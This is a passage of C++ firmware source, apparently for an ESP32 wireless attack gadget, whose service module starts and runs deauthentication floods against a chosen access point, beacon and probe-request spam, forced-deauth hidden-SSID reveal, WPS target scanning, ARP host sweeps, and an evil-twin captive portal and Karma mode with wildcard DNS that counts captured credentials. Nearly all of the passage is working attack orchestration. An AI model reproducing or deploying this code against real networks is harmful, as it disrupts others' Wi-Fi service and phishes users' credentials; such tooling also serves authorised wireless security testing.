  memset(&s_targetAp, 0, sizeof s_targetAp);
  clipCopy(reinterpret_cast<char*>(s_targetAp.ssid), sizeof s_targetAp.ssid, ssid,
           sizeof s_targetAp.ssid - 1);
  s_targetAp.primary = static_cast<uint8_t>(ch);
  s_toolCh = static_cast<uint8_t>(ch);
  WiFi.mode(WIFI_AP);
  WiFi.softAP(".", nullptr, s_toolCh, 1, 4);
  s_toolUsedAp = true;
  esp_wifi_set_channel(s_toolCh, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  s_toolLastMs = millis();
  divrt::setTool(kProbeTool, "running");
  return divcore::OK;
}

uint16_t startHidden(const divcore::CmdIn& cmd, const char** busyGroup, char* why,
                     size_t whyN) {
  int target = 0;
  if (!paramInt(findParam(cmd, "target"), 0, &target) || target < 0 ||
      target >= static_cast<int>(s_n)) {
    if (why && whyN) snprintf(why, whyN, "param:target");
    return divcore::BAD_PARAM;
  }
  const ApRow& row = s_rows[target];
  bool hasMac = false;
  for (int i = 0; i < 6; ++i)
    if (row.bssid[i] != 0) hasMac = true;
  if (!hasMac) {
    if (why && whyN) snprintf(why, whyN, "scan first");
    return divcore::BAD_PARAM;
  }
  uint16_t rc = beginTool(TM_HIDDEN, cmd, kHiddenTool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
  memcpy(s_hiddenTargetMac, row.bssid, 6);
  s_hiddenCh = static_cast<uint8_t>(row.ch);
  s_toolCh = s_hiddenCh;
  s_hiddenRevealed[0] = '\0';
  s_hiddenMgmt = 0;
  s_hiddenHits = 0;
  s_hiddenPending = false;
  s_hiddenDone = false;
  WiFi.mode(WIFI_AP);
  WiFi.softAP(".", nullptr, s_hiddenCh, 1, 4);
  s_toolUsedAp = true;
  s_hiddenCallbackOn = true;
  esp_wifi_set_promiscuous_filter(nullptr);
  esp_wifi_set_promiscuous_rx_cb(hiddenCb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(s_hiddenCh, WIFI_SECOND_CHAN_NONE);
  s_toolLastMs = millis();
  divrt::setTool(kHiddenTool, "running");
  return divcore::OK;
}

uint16_t startWps(const divcore::CmdIn& cmd, const char** busyGroup) {
  uint16_t rc = beginTool(TM_WPS, cmd, kWpsTool, "scan", busyGroup);
  if (rc != divcore::OK) return rc;
  s_wpsState = 1;
  s_wpsStartMs = millis();
  s_wpsDone = false;
  s_wpsErr = false;
  WiFi.mode(WIFI_STA);
  s_toolUsedSta = true;
  WiFi.disconnect(false, true);
  WiFi.scanDelete();
  divrt::setTool(kWpsTool, "scanning");
  return divcore::OK;
}

uint16_t startArp(const divcore::CmdIn& cmd, const char** busyGroup, char* why,
                  size_t whyN) {
  char ssid[33] = "";
  char pass[65] = "";
  if (!paramCopy(findParam(cmd, "ssid"), ssid, sizeof ssid, "")) {
    if (why && whyN) snprintf(why, whyN, "param:ssid");
    return divcore::BAD_PARAM;
  }
  if (!ssid[0]) {
    if (why && whyN) snprintf(why, whyN, "param:ssid");
    return divcore::BAD_PARAM;
  }
  if (!paramCopy(findParam(cmd, "pass"), pass, sizeof pass, "")) {
    if (why && whyN) snprintf(why, whyN, "param:pass");
    return divcore::BAD_PARAM;
  }
  uint16_t rc = beginTool(TM_ARP, cmd, kArpTool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
  clipCopy(s_arpSsid, sizeof s_arpSsid, ssid, sizeof s_arpSsid - 1);
  clipCopy(s_arpPass, sizeof s_arpPass, pass, sizeof s_arpPass - 1);
  s_arpState = 1;
  s_arpStartMs = millis();
  s_arpHostCount = 0;
  s_arpWait = false;
  s_arpDone = false;
  s_arpErr = false;
  WiFi.mode(WIFI_STA);
  s_toolUsedSta = true;
  WiFi.disconnect(false, true);
  WiFi.begin(s_arpSsid, s_arpPass);
  divrt::setTool(kArpTool, "connecting");
  return divcore::OK;
}

uint16_t startPortal(ToolMode mode, const divcore::CmdIn& cmd, const char** busyGroup,
                     char* why, size_t whyN) {
  int ch = 6;
  if (!paramInt(findParam(cmd, "ch"), 6, &ch) || ch < 1 || ch > 13) {
    if (why && whyN) snprintf(why, whyN, "param:ch");
    return divcore::BAD_PARAM;
  }
  char ssid[33] = "";
  if (!paramCopy(findParam(cmd, "ssid"), ssid, sizeof ssid, "FreeWiFi")) {
    if (why && whyN) snprintf(why, whyN, "param:ssid");
    return divcore::BAD_PARAM;
  }
  if (!ssid[0]) {
    if (why && whyN) snprintf(why, whyN, "param:ssid");
    return divcore::BAD_PARAM;
  }
  const char* tool = (mode == TM_KARMA) ? kKarmaTool : kPortalTool;
  uint16_t rc = beginTool(mode, cmd, tool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
  clipCopy(s_portalSsid, sizeof s_portalSsid, ssid, sizeof s_portalSsid - 1);
  s_toolCh = static_cast<uint8_t>(ch);
  s_portalCredCount = 0;
  s_portalLastUser[0] = '\0';
  WiFi.mode(WIFI_AP);
  bool apOk = WiFi.softAP(ssid, nullptr, ch);
  // Explicit IP + lease range, then make sure the AP DHCPS is running. On this
  // Arduino core/IDF build plain WiFi.softAP from WIFI_OFF left the AP netif
  // down; this path also starts DHCP deterministically after the PCAP .bss fix.
  bool cfgOk = WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1),
                                 IPAddress(255, 255, 255, 0), IPAddress(192, 168, 4, 10));
  esp_netif_t* apn = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
  if (apn) (void)esp_netif_dhcps_start(apn);
  s_toolUsedAp = true;
  s_dns.setErrorReplyCode(DNSReplyCode::NoError);
  const bool dnsOk = s_dns.start(53, "*", WiFi.softAPIP());
  portalRegisterRoutes();
  s_http.begin();
  s_portalHttpUp = true;
  Serial.printf("[svc] portal up ap=%d cfg=%d dns=%d heap=%u\n", apOk ? 1 : 0,
                cfgOk ? 1 : 0, dnsOk ? 1 : 0,
                static_cast<unsigned>(ESP.getFreeHeap()));
  s_toolLastMs = millis();
  divrt::setTool(tool, "running");
  return divcore::OK;
}


void tickTool(uint32_t now) {
  if (feature_active) {
    if (s_tool == TM_PTM) finishPtm(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_DD) finishDd(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_BEACON) finishBeacon(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_DEAUTH) finishDeauth(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_PROBE) finishProbe(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_HIDDEN) finishHidden(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_WPS) finishWps(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_ARP) finishArp(divcore::BUSY, "aborted legacy");
    else if (s_tool == TM_PORTAL || s_tool == TM_KARMA)
      finishPortal(s_tool, divcore::BUSY, "aborted legacy");
    return;
  }
  if (s_tool == TM_PTM) {
    if (s_toolStopReq || now - s_toolStartMs >= kMonitorLimitMs) {
      finishPtm(divcore::OK, s_toolStopReq ? "client stop" : "60s limit");
      return;
    }
    if (now - s_toolLastMs >= 500) {
      s_toolLastMs = now;
      s_monCh = static_cast<uint8_t>((s_monCh % 13) + 1);
      esp_wifi_set_channel(s_monCh, WIFI_SECOND_CHAN_NONE);
      const uint32_t frames = s_ptmFrames;
      const int32_t avg = frames ? s_ptmRssiSum / static_cast<int32_t>(frames) : 0;
      char line[140];
      char data[96];
      snprintf(line, sizeof line, "RX ch=%u frames=%lu rssi=%d",
               static_cast<unsigned>(s_monCh), static_cast<unsigned long>(frames),
               static_cast<int>(avg));
      snprintf(data, sizeof data, "{\"frames\":%lu,\"rssi\":%d}",
               static_cast<unsigned long>(frames), static_cast<int>(avg));
      emitToolEvent("rx", line, data);
    }
    divrt::setTool(s_toolName, "running", 0, 0, now - s_toolStartMs);
    return;
  }
  if (s_tool == TM_DD) {
    if (s_toolStopReq || now - s_toolStartMs >= kMonitorLimitMs) {
      finishDd(divcore::OK, s_toolStopReq ? "client stop" : "60s limit");
      return;
    }
    if (now - s_toolLastMs >= 500) {
      s_toolLastMs = now;
      s_monCh = static_cast<uint8_t>((s_monCh % 13) + 1);
      esp_wifi_set_channel(s_monCh, WIFI_SECOND_CHAN_NONE);
    }
    if (s_ddPending && now - s_toolEventMs >= 200) {
      s_ddPending = false;
      s_toolEventMs = now;
      ++s_toolTx;
      char mac[18];
      snprintf(mac, sizeof mac, "%02X:%02X:%02X:%02X:%02X:%02X", s_ddMac[0], s_ddMac[1],
               s_ddMac[2], s_ddMac[3], s_ddMac[4], s_ddMac[5]);
      char line[120];
      char data[96];
      snprintf(line, sizeof line, "RX deauth %s rssi=%d", mac, static_cast<int>(s_ddRssi));
      snprintf(data, sizeof data, "{\"deauths\":%lu,\"events\":%lu}",
               static_cast<unsigned long>(s_ddCount),
               static_cast<unsigned long>(s_toolTx));
      emitToolEvent("rx", line, data);
    }
    divrt::setTool(s_toolName, "running", 0, 0, now - s_toolStartMs);
    return;
  }
  if (s_tool == TM_BEACON) {
    if (s_toolStopReq || now - s_toolStartMs >= kAttackLimitMs) {
      finishBeacon(divcore::OK, s_toolStopReq ? "client stop" : "30s limit");
      return;
    }
    if (now - s_toolLastMs >= 5) {
      s_toolLastMs = now;
      const int nSsids = BeaconSpammer::ssidCountForService();
      const uint16_t len = BeaconSpammer::buildBeaconForService(
          s_beaconIdx, s_toolCh, s_beaconPkt, sizeof s_beaconPkt);
      if (len > 0 && nSsids > 0) {
        esp_wifi_set_channel(s_toolCh, WIFI_SECOND_CHAN_NONE);
        for (int n = 0; n < 3; ++n) {
          if (esp_wifi_80211_tx(WIFI_IF_AP, s_beaconPkt, len, false) == ESP_OK)
            ++s_toolTx;
        }
        s_beaconIdx = static_cast<uint8_t>((s_beaconIdx + 1) % nSsids);
      }
    }
    if (now - s_toolEventMs >= 500) {
      s_toolEventMs = now;
      char line[120];
      char data[96];
      snprintf(line, sizeof line, "TX beacon idx=%u ch=%u tx=%lu",
               static_cast<unsigned>(s_beaconIdx), static_cast<unsigned>(s_toolCh),
               static_cast<unsigned long>(s_toolTx));
      snprintf(data, sizeof data, "{\"tx\":%lu,\"ch\":%u}",
               static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
      emitToolEvent("tx", line, data);
    }
    divrt::setTool(s_toolName, "running", 0, 0, now - s_toolStartMs);
    return;
  }
  if (s_tool == TM_DEAUTH) {
    if (s_toolStopReq || now - s_toolStartMs >= kAttackLimitMs) {
      finishDeauth(divcore::OK, s_toolStopReq ? "client stop" : "30s limit");
      return;
    }
    if (now - s_toolLastMs >= 50) {
      s_toolLastMs = now;
      Deauther::sendDeauthForService(s_targetAp.bssid, s_toolCh);
      ++s_toolTx;
    }
    if (now - s_toolEventMs >= 500) {
      s_toolEventMs = now;
      char line[120];
      char data[96];
      snprintf(line, sizeof line, "TX deauth ch=%u tx=%lu",
               static_cast<unsigned>(s_toolCh), static_cast<unsigned long>(s_toolTx));
      snprintf(data, sizeof data, "{\"tx\":%lu,\"ch\":%u}",
               static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
      emitToolEvent("tx", line, data);
    }
    divrt::setTool(s_toolName, "running", 0, 0, now - s_toolStartMs);
    return;
  }
  if (s_tool == TM_PROBE) {
    if (s_toolStopReq || now - s_toolStartMs >= kAttackLimitMs) {
      finishProbe(divcore::OK, s_toolStopReq ? "client stop" : "30s limit");
      return;
    }
    if (now - s_toolLastMs >= 10) {
      s_toolLastMs = now;
      ProbeRequestFlood::sendProbeForService(&s_targetAp, s_toolCh);
      ++s_toolTx;
    }
    if (now - s_toolEventMs >= 500) {
      s_toolEventMs = now;
      char line[120];
      char data[96];
      snprintf(line, sizeof line, "TX probe ch=%u tx=%lu",
               static_cast<unsigned>(s_toolCh), static_cast<unsigned long>(s_toolTx));
      snprintf(data, sizeof data, "{\"tx\":%lu,\"ch\":%u}",
               static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
      emitToolEvent("tx", line, data);
    }
    divrt::setTool(s_toolName, "running", 0, 0, now - s_toolStartMs);
    return;
  }
  if (s_tool == TM_HIDDEN) {
    if (s_toolStopReq || now - s_toolStartMs >= kAttackLimitMs) {
      finishHidden(divcore::OK, s_toolStopReq ? "client stop" : "30s limit");
      return;
    }
    if (now - s_toolLastMs >= 80) {
      s_toolLastMs = now;
      HiddenSsidReveal::forceDeauthForService(s_hiddenTargetMac, s_hiddenCh);
      ++s_toolTx;
    }
    if (s_hiddenPending) {
      char got[33];
      for (int i = 0; i < 33; ++i) got[i] = s_hiddenPendingSsid[i];
      got[32] = '\0';
      s_hiddenPending = false;
      if (got[0] && strcmp(got, s_hiddenRevealed) != 0) {
        clipCopy(s_hiddenRevealed, sizeof s_hiddenRevealed, got,
                 sizeof s_hiddenRevealed - 1);
        ++s_hiddenHits;
        char line[120];
        char data[96];
        snprintf(line, sizeof line, "RX hidden %s", got);
        snprintf(data, sizeof data, "{\"ssid\":\"%s\",\"hits\":%lu}", got,
                 static_cast<unsigned long>(s_hiddenHits));
        emitToolEvent("rx", line, data);
      }
    }
    divrt::setTool(s_toolName, "running", 0, 0, now - s_toolStartMs);
    return;
  }
  if (s_tool == TM_WPS) {
    if (s_toolStopReq) {
      if (s_wpsState == 2) (void)esp_wifi_scan_stop();
      finishWps(divcore::OK, "client stop");
      return;
    }
    if (s_wpsState == 1) {
      if (now - s_wpsStartMs < kSettleMs) return;
      const int16_t ret = WiFi.scanNetworks(true, true, false, kDwellMs);
      if (ret != WIFI_SCAN_RUNNING && ret < 0) {
        finishWps(divcore::HW_FAULT, "scan start failed");
        return;
      }
      s_wpsState = 2;
      s_wpsStartMs = now;
      return;
    }
    if (s_wpsState == 2) {
      const int n = WiFi.scanComplete();
      if (n == WIFI_SCAN_RUNNING) {
        if (now - s_wpsStartMs > kDeadlineMs) finishWps(divcore::TIMEOUT, "timeout");
        return;
      }
      if (n == WIFI_SCAN_FAILED) {
        finishWps(divcore::HW_FAULT, "scan failed");
        return;
      }
      s_n = 0;
      if (n > 0) {
        uint16_t apNum = static_cast<uint16_t>(n > kMaxAps ? kMaxAps : n);
        // Allocated only during the scan: keeping 32 wifi_ap_record_t (≈3.5 KB)
        // static left too little heap for WiFi AP start on this BLE+WiFi build.
        wifi_ap_record_t* recs = static_cast<wifi_ap_record_t*>(
            malloc(sizeof(wifi_ap_record_t) * apNum));
        if (recs) {
          if (esp_wifi_scan_get_ap_records(&apNum, recs) == ESP_OK) {
            for (uint16_t i = 0; i < apNum && s_n < kMaxAps; ++i) {
              if (!recs[i].wps) continue;
              ApRow& r = s_rows[s_n];
              clipCopy(r.ssid, sizeof r.ssid,
                       reinterpret_cast<const char*>(recs[i].ssid),
                       sizeof r.ssid - 1);
              r.rssi = static_cast<int16_t>(recs[i].rssi);
              r.ch = static_cast<uint16_t>(recs[i].primary);
              clipCopy(r.auth, sizeof r.auth, authName(recs[i].authmode),
                       sizeof r.auth - 1);
              memcpy(r.bssid, recs[i].bssid, 6);
              ++s_n;
            }
          }
          free(recs);
        }
      }
      for (uint8_t i = 1; i < s_n; ++i) {
        ApRow key = s_rows[i];
        int j = static_cast<int>(i) - 1;
        while (j >= 0 && s_rows[j].rssi < key.rssi) {
          s_rows[j + 1] = s_rows[j];
          --j;
        }
        s_rows[j + 1] = key;
      }
      WiFi.scanDelete();
      finishWps(divcore::OK, "done");
      return;
    }
    return;
  }
  if (s_tool == TM_ARP) {
    if (s_toolStopReq) {
      finishArp(divcore::OK, "client stop");
      return;
    }
    if (s_arpState == 1) {
      if (WiFi.status() == WL_CONNECTED) {
        netif* nif = staNetif();
        if (!nif) {
          finishArp(divcore::HW_FAULT, "no netif");
          return;
        }
        const uint32_t localIp = ipv4Host(WiFi.localIP());
        const uint32_t mask = ipv4Host(WiFi.subnetMask());
        const uint32_t network = localIp & mask;
        const uint32_t broadcast = network | (~mask);
        uint32_t startHost = network + 1;
        uint32_t endHost = (broadcast > startHost) ? (broadcast - 1) : startHost;
        if ((endHost - startHost + 1) > 254) {
          const uint32_t base = localIp & 0xFFFFFF00u;
          startHost = base + 1;
          endHost = base + 254;
          if (startHost < network + 1) startHost = network + 1;
          if (endHost > broadcast - 1) endHost = broadcast - 1;
        }
        s_arpNextHost = startHost;
        s_arpLastHost = endHost;
        s_arpWait = false;
        s_arpState = 2;
        s_arpHostCount = 0;
        divrt::setTool(kArpTool, "scanning");
      } else if (now - s_arpStartMs > 15000) {
        finishArp(divcore::TIMEOUT, "connect timeout");
        return;
      }
      return;
    }
    if (s_arpState == 2) {
      netif* nif = staNetif();
      if (!nif) {
        finishArp(divcore::HW_FAULT, "no netif");
        return;
      }
      if (s_arpWait) {
        if (now < s_arpWaitUntil) return;
        for (uint32_t ip = s_arpBatchStart; ip <= s_arpBatchEnd; ++ip) {
          ip4_addr_t target;
          ipv4ToLwip(ip, &target);
          struct eth_addr* eth = nullptr;
          const ip4_addr_t* tip = nullptr;
          if (etharp_find_addr(nif, &target, &eth, &tip) >= 0 && eth &&
              s_arpHostCount < kMaxArpHosts) {
            ArpHost& h = s_arpHosts[s_arpHostCount++];
            h.ip = ip;
            memcpy(h.mac, eth->addr, 6);
          }
        }
        s_arpWait = false;
        if (s_arpNextHost > s_arpLastHost) {
          finishArp(divcore::OK, "done");
          return;
        }
        return;
      }
      if (s_arpNextHost > s_arpLastHost) {
        finishArp(divcore::OK, "done");
        return;
      }
      s_arpBatchStart = s_arpNextHost;
      s_arpBatchEnd = s_arpBatchStart + 7;
      if (s_arpBatchEnd > s_arpLastHost) s_arpBatchEnd = s_arpLastHost;
      const uint32_t localIp = ipv4Host(WiFi.localIP());
      for (uint32_t ip = s_arpBatchStart; ip <= s_arpBatchEnd; ++ip) {
        if (ip == localIp) continue;
        ip4_addr_t target;
        ipv4ToLwip(ip, &target);
        etharp_request(nif, &target);
      }
      s_arpNextHost = s_arpBatchEnd + 1;
      s_arpWait = true;
      s_arpWaitUntil = now + 80;
      if (now - s_toolEventMs >= 500) {
        s_toolEventMs = now;
        char line[120];
        char data[96];
        snprintf(line, sizeof line, "ARP hosts=%u",
                 static_cast<unsigned>(s_arpHostCount));
        snprintf(data, sizeof data, "{\"hosts\":%u}",
                 static_cast<unsigned>(s_arpHostCount));
        emitToolEvent("rx", line, data);
      }
      divrt::setTool(kArpTool, "scanning", 0, 0, now - s_toolStartMs);
      return;
    }
    return;
  }
  if (s_tool == TM_PORTAL || s_tool == TM_KARMA) {
    if (s_toolStopReq || now - s_toolStartMs >= kPortalLimitMs) {
      finishPortal(s_tool, divcore::OK, s_toolStopReq ? "client stop" : "60s limit");
      return;
    }
    if (s_portalHttpUp) {
      s_dns.processNextRequest();
      s_http.handleClient();
    }
    if (now - s_toolLastMs >= 500) {
      s_toolLastMs = now;
      const unsigned clients = static_cast<unsigned>(WiFi.softAPgetStationNum());
      char line[140];
      char data[96];
      snprintf(line, sizeof line, "TX portal clients=%u creds=%u", clients,
               static_cast<unsigned>(s_portalCredCount));
      snprintf(data, sizeof data, "{\"clients\":%u,\"creds\":%u}", clients,
               static_cast<unsigned>(s_portalCredCount));
      emitToolEvent("tx", line, data);
    }
    divrt::setTool(s_toolName, "running", 0, 0, now - s_toolStartMs);
    return;
  }
}

bool owns_(const char* tool) { return tool && strncmp(tool, "wifi.", 5) == 0; }

void begin_() {}

void tick_(uint32_t now) {
  if (s_phase == PH_START) {
    if (s_stopReq) {
      copyRows(0);
      finishOk(true);
      return;
    }
    if (now - s_startMs < kSettleMs) return;
    const int16_t ret = WiFi.scanNetworks(true, true, false, kDwellMs);
    if (ret != WIFI_SCAN_RUNNING && ret < 0) {
      finishErr(divcore::HW_FAULT, "scan start failed");
      return;
    }
    s_startMs = millis();
    s_phase = PH_SCAN;
    return;
  }
  if (s_phase != PH_SCAN) {
    if (s_tool != TM_NONE) tickTool(now);
    return;
  }
  // A legacy TFT feature takes the radio/TFT without telling us; give up instead
  // of fighting it for the WiFi driver.
  if (feature_active) {
    // Keep the previous table: it is still the last known good scan.
    finishErr(divcore::BUSY, "aborted legacy");
    return;
  }
  const int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    if (s_stopReq) {
      if (now - s_stopMs > kStopGraceMs) {
        // Cancelled and the driver never posted its results: report an empty list.
        copyRows(0);
        finishOk(true);
      }
      return;
    }
    if (now - s_startMs > kDeadlineMs) finishErr(divcore::TIMEOUT, "timeout");
    return;
  }
  if (n == WIFI_SCAN_FAILED) {
    finishErr(divcore::HW_FAULT, "scan failed");
    return;
  }
  copyRows(n);
  finishOk(s_stopReq);
}

uint16_t dispatch_(const divcore::CmdIn& cmd, char* why, size_t whyN,
                   const char** busyGroup) {
  if (strcmp(cmd.action, "stop") == 0) {
    if (strcmp(cmd.tool, kTool) == 0) {
      // wifi.scan keeps its async-cancel + grace path.
      if ((s_phase == PH_SCAN || s_phase == PH_START) && !s_stopReq) {
        s_stopReq = true;
        s_stopMs = millis();
        (void)esp_wifi_scan_stop();
        Serial.println("[svc] wifi.scan stop requested");
      } else if (s_phase != PH_SCAN && s_phase != PH_START) {
        const char* o = divrt::owner();
        if (o && o[0] && strcmp(o, kOwner) == 0) divrt::release(kOwner);
        if (strcmp(divcore::state().tool.id, kTool) == 0) {
          divrt::setTool(kTool, "idle");
          s_phase = PH_IDLE;
        }
      }
      return divcore::OK;
    }
    if (s_tool != TM_NONE) {
      if (s_toolName && strcmp(s_toolName, cmd.tool) == 0) s_toolStopReq = true;
    } else {
      const char* o = divrt::owner();
      if (o && o[0] && strcmp(o, cmd.tool) == 0) divrt::release(cmd.tool);
      if (strcmp(divcore::state().tool.id, cmd.tool) == 0)
        divrt::setTool(cmd.tool, "idle");
    }
    return divcore::OK;
  }
  if (strcmp(cmd.tool, kTool) == 0) {
    if (strcmp(cmd.action, "scan") == 0) return startScan(cmd, busyGroup);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kPtmTool) == 0) {
    if (strcmp(cmd.action, "start") == 0) return startPtm(cmd, busyGroup);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kDdTool) == 0) {
    if (strcmp(cmd.action, "start") == 0) return startDd(cmd, busyGroup);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kBeaconTool) == 0) {
    if (strcmp(cmd.action, "start") == 0)
      return startBeacon(cmd, busyGroup, why, whyN);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kDeauthTool) == 0) {
    if (strcmp(cmd.action, "start") == 0)
      return startDeauth(cmd, busyGroup, why, whyN);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kProbeTool) == 0) {
    if (strcmp(cmd.action, "start") == 0)
      return startProbe(cmd, busyGroup, why, whyN);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kHiddenTool) == 0) {
    if (strcmp(cmd.action, "start") == 0)
      return startHidden(cmd, busyGroup, why, whyN);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kWpsTool) == 0) {
    if (strcmp(cmd.action, "scan") == 0) return startWps(cmd, busyGroup);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kArpTool) == 0) {
    if (strcmp(cmd.action, "start") == 0)
      return startArp(cmd, busyGroup, why, whyN);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kPortalTool) == 0) {
    if (strcmp(cmd.action, "start") == 0)
      return startPortal(TM_PORTAL, cmd, busyGroup, why, whyN);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kKarmaTool) == 0) {
    if (strcmp(cmd.action, "start") == 0)
      return startPortal(TM_KARMA, cmd, busyGroup, why, whyN);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (why && whyN) snprintf(why, whyN, "legacy");
  return divcore::UNSUPPORTED;
}

size_t status_(const char* tool, char* out, size_t n) {
  if (!out || n == 0) return 0;
  int len;
  if (tool && strcmp(tool, kTool) == 0) {
    len = snprintf(out, n, "{\"state\":\"%s\",\"aps\":%u,\"ch\":%u}", phaseName(),
                   static_cast<unsigned>(s_n), static_cast<unsigned>(s_busiest));
  } else if (tool && strcmp(tool, kPtmTool) == 0) {
    const uint32_t frames = s_ptmFrames;
    const int32_t avg = frames ? s_ptmRssiSum / static_cast<int32_t>(frames) : 0;
    const char* st = s_tool == TM_PTM ? "running" : (s_ptmErr ? "error" : "idle");
    len = snprintf(out, n,
                   "{\"state\":\"%s\",\"ch\":%u,\"packets\":%lu,\"rssi\":%d}",
                   st, static_cast<unsigned>(s_monCh),
                   static_cast<unsigned long>(frames), static_cast<int>(avg));
  } else if (tool && strcmp(tool, kDdTool) == 0) {
    const char* st = s_tool == TM_DD ? "running" : "idle";
    len = snprintf(out, n,
                   "{\"state\":\"%s\",\"deauths\":%lu,\"events\":%lu}",
                   st, static_cast<unsigned long>(s_ddCount),
                   static_cast<unsigned long>(s_toolTx));
  } else if (tool && strcmp(tool, kBeaconTool) == 0) {
    const char* st = s_tool == TM_BEACON ? "running" : "idle";
    len = snprintf(out, n, "{\"state\":\"%s\",\"ch\":%u,\"tx\":%lu}", st,
                   static_cast<unsigned>(s_toolCh),
                   static_cast<unsigned long>(s_toolTx));
  } else if (tool && strcmp(tool, kDeauthTool) == 0) {
    const char* st = s_tool == TM_DEAUTH ? "running" : "idle";
    len = snprintf(out, n, "{\"state\":\"%s\",\"ch\":%u,\"tx\":%lu}", st,
                   static_cast<unsigned>(s_toolCh),
                   static_cast<unsigned long>(s_toolTx));
  } else if (tool && strcmp(tool, kProbeTool) == 0) {
    const char* st = s_tool == TM_PROBE ? "running" : "idle";
    len = snprintf(out, n, "{\"state\":\"%s\",\"ch\":%u,\"tx\":%lu}", st,
                   static_cast<unsigned>(s_toolCh),
                   static_cast<unsigned long>(s_toolTx));
  } else if (tool && strcmp(tool, kHiddenTool) == 0) {
    const char* st =
        s_tool == TM_HIDDEN ? "running" : (s_hiddenDone ? "done" : "idle");
    len = snprintf(out, n,
                   "{\"state\":\"%s\",\"ssid\":\"%s\",\"mgmt\":%lu,\"hits\":%lu}",
                   st, s_hiddenRevealed, static_cast<unsigned long>(s_hiddenMgmt),
                   static_cast<unsigned long>(s_hiddenHits));
  } else if (tool && strcmp(tool, kWpsTool) == 0) {
    const char* st = s_tool == TM_WPS ? "scanning"
                     : s_wpsErr ? "error"
                     : s_wpsDone ? "done"
                                 : "idle";
    len = snprintf(out, n, "{\"state\":\"%s\",\"count\":%u}", st,
                   static_cast<unsigned>(s_n));
  } else if (tool && strcmp(tool, kArpTool) == 0) {
    const char* st = s_tool == TM_ARP
                         ? (s_arpState == 1 ? "connecting" : "scanning")
                         : s_arpErr ? "error" : s_arpDone ? "done" : "idle";
    len = snprintf(out, n, "{\"state\":\"%s\",\"hosts\":%u}", st,
                   static_cast<unsigned>(s_arpHostCount));
  } else if (tool && (strcmp(tool, kPortalTool) == 0 || strcmp(tool, kKarmaTool) == 0)) {
    const bool running = (strcmp(tool, kPortalTool) == 0 ? s_tool == TM_PORTAL
                                                          : s_tool == TM_KARMA);
    len = snprintf(out, n, "{\"state\":\"%s\",\"clients\":%u,\"creds\":%u}",
                   running ? "running" : "idle",
                   static_cast<unsigned>(running ? WiFi.softAPgetStationNum() : 0),
                   static_cast<unsigned>(s_portalCredCount));
  } else {
    len = snprintf(out, n, "{\"state\":\"idle\"}");
  }
  return len < 0 ? 0 : static_cast<size_t>(len);
}

}  // namespace

const Service kWifiService = {"wifi", owns_, begin_, tick_, dispatch_, status_};

int wifiRows() { return s_n; }

const ApRow* wifiRow(int i) {
  if (i < 0 || i >= static_cast<int>(s_n)) return nullptr;
  return &s_rows[i];
}

}  // namespace divsvc
